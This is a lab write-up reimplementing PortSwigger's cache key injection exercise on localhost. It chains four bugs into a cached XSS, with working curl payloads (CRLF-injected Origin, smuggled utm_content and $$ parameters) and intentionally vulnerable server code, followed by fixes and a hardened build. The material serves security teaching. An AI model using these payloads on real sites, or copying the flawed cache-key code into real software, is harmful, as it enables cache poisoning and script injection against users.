# Lab: Cache key injection

White-box reimplementation of the PortSwigger Web Security Academy lab
[Cache key injection](https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws/lab-web-cache-poisoning-cache-key-injection)
(PRACTITIONER).

Four independent bugs are chained into a single exploit that runs `alert(1)` in
the victim's browser — no interaction from the victim beyond visiting the home
page.

---

## 1. TL;DR — run it

```bash
docker compose up --build
# vulnerable : http://127.0.0.1:6900
# hardened   : http://127.0.0.1:6901

# in another shell, prove the whole chain end-to-end
py tests/verify_cache_key_injection.py     # 55 passed, 0 failed -> RESULT: SOLVED
```

Want it without Docker (faster while iterating):

```bash
LAB_PORT=6900 py server.py &
LAB_PORT=6901 py secure_server.py &
py tests/verify_cache_key_injection.py
```

Everything is stdlib Python — no third-party dependency, because the attack
needs byte-exact control over response headers.

---

## 2. The challenge

The site is an ordinary login-gated blog front end sitting behind a cache that
honours `Cache-Control: max-age`. The home page `/` redirects to `/login`, the
login page imports `/js/localize.js` to set the `lang` cookie, and the cache key
is exposed for debugging through `Pragma: x-get-cache-key`.

To solve the lab you must make the victim's browser execute `alert(1)`. The
victim visits `/` roughly once a minute and does nothing else.

`GET /js/localize.js?cors=1` reflects the `Origin` request header. That is not
enough on its own — the reflected value is not part of the cache key, so a
poisoned response can only be delivered to a victim who sends the same custom
header. Four separate weaknesses have to be combined to turn that into a
self-delivering XSS.

---

## 3. Step-by-step solution

### Step 1 — find the cache oracle

```bash
curl -s -D- -o /dev/null 'http://127.0.0.1:6900/' -H 'Pragma: x-get-cache-key'
```

```
HTTP/1.1 302 Found
X-Cache-Key: /   [effective key: '/']
Location: /login?lang=en
X-Cache: miss
Cache-Control: max-age=60
```

The debug suffix `[effective key: ...]` is the oracle: it tells you exactly
which key the response was stored under. On the real Academy instance only the
raw `X-Cache-Key: <url>$$Origin=<origin>` is exposed; the suffix here exists to
make the mechanism visible without a proxy.

### Step 2 — bug 1: `utm_content` is stripped from the key

```bash
curl -s -D- -o /dev/null 'http://127.0.0.1:6900/login?lang=en'                     -H 'Pragma: x-get-cache-key' | grep X-Cache-Key
curl -s -D- -o /dev/null 'http://127.0.0.1:6900/login?lang=en?utm_content=abc'     -H 'Pragma: x-get-cache-key' | grep X-Cache-Key
```

```
X-Cache-Key: /login?lang=en   [effective key: '/login?lang=en']
X-Cache-Key: /login?lang=en?utm_content=abc   [effective key: '/login?lang=en']
```

A flawed regex removes `?utm_content=...` from the key — but the application
still parses the rest of the query string. In a URL that already has a `?`, a
second `?` therefore smuggles unkeyed parameters:

```
/login?lang=en?utm_content=z&cors=1&x=1
        ^^^^^^^^^^^^^^^ stripped from the key
                            ^^^^^^^^^^^^ still parsed by the app
```

Effective key: `/login?lang=en&cors=1&x=1`. The attacker can now fill any cache
entry without the key changing.

### Step 3 — bug 1b: `$$` truncates the effective key

```bash
curl -s -D- -o /dev/null 'http://127.0.0.1:6900/js/localize.js?lang=en&cors=1&x=1'        -H 'Pragma: x-get-cache-key' | grep X-Cache-Key
curl -s -D- -o /dev/null 'http://127.0.0.1:6900/js/localize.js?lang=en&cors=1&x=1$$zz'     -H 'Pragma: x-get-cache-key' | grep X-Cache-Key
```

```
X-Cache-Key: /js/localize.js?lang=en&cors=1&x=1   [effective key: '/js/localize.js?lang=en&cors=1&x=1']
X-Cache-Key: /js/localize.js?lang=en&cors=1&x=1$$zz   [effective key: '/js/localize.js?lang=en&cors=1&x=1']
```

`$$` is the separator the cache uses before appending `Origin=...`. The key is
truncated there — and then URL-decoded. Two consequences:

* the attacker can address an existing entry with a *different* URL (needed to
  put the CRLF payload on the request line, because CRLF is not allowed in a
  header value);
* `%0d%0a` inside the URL survives into the key as a real CRLF after decoding.

### Step 4 — bug 3: CRLF injection via the decoded `Origin`

```bash
curl -s -D- -o /dev/null 'http://127.0.0.1:6900/js/localize.js?lang=en&cors=1&cb=hdr' \
  -H 'Origin: x%0d%0aContent-Length:%208%0d%0a%0d%0aalert(1)'
```

```
HTTP/1.1 200 OK
Content-Type: application/javascript; charset=utf-8
X-Cache: miss
Cache-Control: max-age=60
Access-Control-Allow-Origin: x
Content-Length: 8

alert(1)
```

The `Origin` value is URL-decoded and reflected verbatim into
`Access-Control-Allow-Origin`. `%0d%0a` becomes a real CRLF, so the attacker
injects a `Content-Length: 8` header and the body `alert(1)` — replacing the
real script entirely.

### Step 5 — bug 2: client-side parameter pollution in the login page

```bash
curl -s 'http://127.0.0.1:6900/login/?lang=en%26cors%3D1%26x%3D1%24%24zz%23' | grep localize
```

```html
<script src='/js/localize.js?lang=en&cors=1&x=1$$zz#&cors=0'></script>
```

`lang` is interpolated into the `src` without URL-encoding, so its `&` and `#`
act as real URL delimiters: the attacker controls the parameters of the
localize.js request, and the `#` fragment makes the browser drop the trailing
`&cors=0`.

### Step 6 — put it together

**6a. Poison the localize.js entry.** The `$$zz` suffix is unkeyed (step 3) and
the injected `Content-Length` replaces the body (step 4):

```bash
curl -s -o /dev/null 'http://127.0.0.1:6900/js/localize.js?lang=en&cors=1&x=1$$zz' \
  -H 'Origin: x%0d%0aContent-Length:%208%0d%0a%0d%0aalert(1)'

# confirm: the *normalised* key is now poisoned
curl -s 'http://127.0.0.1:6900/js/localize.js?lang=en&cors=1&x=1'
```

```
HTTP/1.1 200 OK
X-Cache: hit
Content-Length: 8

alert(1)
```

**6b. Poison the home page.** `utm_content` is unkeyed (step 2), so a request the
victim never makes still fills the entry for `/`. The `lang` cookie supplies the
redirect target, and in the vulnerable build it is passed through verbatim:

```bash
curl -s -o /dev/null 'http://127.0.0.1:6900/?utm_content=zz' \
  -H 'Cookie: lang=en%26cors%3D1%26x%3D1%24%24zz%23'
```

```
HTTP/1.1 302 Found
Location: /login?lang=en%26cors%3D1%26x%3D1%24%24zz%23
X-Cache: miss
```

**6c. Be the victim.**

```
GET /                       -> 302 (cached) Location: /login?lang=en%26cors...
GET /login?lang=...         -> 302 (cached) Location: /login/?lang=en%26cors%3D1...
GET /login/?lang=...        -> 200  <script src='/js/localize.js?lang=en&cors=1&x=1$$zz#&cors=0'>
GET /js/localize.js?lang=en&cors=1&x=1$$zz
                            -> HIT, Content-Length: 8, body: alert(1)
```

The browser drops the fragment (`#&cors=0`) before sending the request, so the
URL it fetches normalises to the poisoned key. `alert(1)` executes in the
victim's browser — twice-poisoned, zero interaction.

The whole chain is asserted by the test suite:

```
[vulnerable] FULL CHAIN - poison both entries, then be the victim
  [OK]   a) poison response carries alert(1)
  [OK]   b) Location carries the CSPP payload
  [OK]   c) victim's first hop is a redirect
  [OK]   c) browser address drops the fragment
  [OK]   c) script request hits the poisoned entry
  [OK]   c) POISONED SCRIPT BODY IS SERVED
  [OK]   c) second victim is poisoned too
```

---

## 4. White-box: where the bugs live

Everything is in [`server.py`](server.py).

### Bug 1 — the flawed cache-key normalisation

```python
UTM_RE = re.compile(r"[?&]utm_content=[^&]*")

def cache_key(path_and_query):
    url = UTM_RE.sub("", path_and_query)      # utm_content stripped
    url = urllib.parse.unquote(url)           # key URL-decoded ...
    return url.split("$$", 1)[0]              # ... and truncated at $$
```

Three mistakes in four lines: a parameter is excluded from the key, the key is
decoded (so `%0d%0a` becomes CRLF), and it is truncated at a separator the
client can supply.

### Bug 2 — the CSPP sink

```python
def login_page(raw_lang, host):
    src_lang = raw_lang          # not URL-encoded
    ...
    "<script src='/js/localize.js?lang=%s&cors=0'></script>" % src_lang
```

### Bug 3 — the reflected, decoded `Origin`

```python
if cors == "1" and origin is not None:
    hdrs["Access-Control-Allow-Origin"] = urllib.parse.unquote(origin)
```

and the serializer, which honours a CRLF that arrives inside a header value:

```python
for k, v in headers.items():
    if "\r\n" in v:                      # raw CRLF smuggled through a value
        injected = v
        lines.append("%s: %s" % (k, v.split("\r\n", 1)[0]))
        continue
    lines.append("%s: %s" % (k, v))

if injected is not None:
    return ("\r\n".join(lines) + "\r\n" + injected.split("\r\n", 1)[1]).encode()
```

### Bug 4 — no `Vary: origin`

`Origin` is never part of the key and no `Vary` header is emitted, so one
poisoned response is served to every later visitor.

### The hardened build

[`secure_server.py`](secure_server.py) flips `SECURE=1`, which:

* keys the cache on the URL exactly as received — no parameter stripping, no
  decoding, no `$$` truncation;
* URL-encodes `lang` before it reaches the `src` attribute;
* only echoes an `Origin` matching `^https?://[A-Za-z0-9.\-]+(:\d+)?$` and never
  decodes it;
* emits `Vary: origin` on every cacheable response.

The verify script runs the identical suite against both builds — 55 checks pass,
and on the hardened one every chain step is blocked.

---

## 5. How to fix it

| # | Weakness | Fix |
|---|----------|-----|
| 1 | `utm_content` removed from the cache key | Key on the **entire** query string. Marketing parameters may be ignored by the application, never by the cache. |
| 1b | Key URL-decoded and truncated at `$$` | Never transform the key: hash it, or encode it, but do not normalise it with anyone's data. |
| 2 | `lang` interpolated into `src` unescaped | `encodeURIComponent()` on every interpolated URL component (or build the URL with `URL`/`URLSearchParams`). |
| 3 | `Origin` decoded and reflected | Validate against a strict scheme/host allow-list; never decode; never reflect unvalidated input into headers. |
| 4 | No `Vary: origin` | Cache on `Origin`, or never cache a response whose body depends on a request header. |

Defence in depth: the cache should not store responses that contain a
`Set-Cookie`, and any origin allowed through CORS should be an explicit
allow-list entry rather than a reflection.

---

## 6. Study checklist

- [ ] Why does `utm_content` being unkeyed matter even though the app never uses it?
- [ ] What is the difference between the URL the client requests and the effective cache key?
- [ ] Why must the injected `Origin` be lowercase on HTTP/2?
- [ ] Why does the `#` fragment in the `src` make the browser drop `&cors=0`?
- [ ] Why is a second `?` inside a query string not just a parsing curiosity?
- [ ] What single header change would have prevented the CRLF injection?

---

*Tái hiện white-box cho bộ [PortSwigger Labs write-ups](../../../README.md). Nguồn: PortSwigger Web Security Academy — [Cache key injection](https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws/lab-web-cache-poisoning-cache-key-injection).*
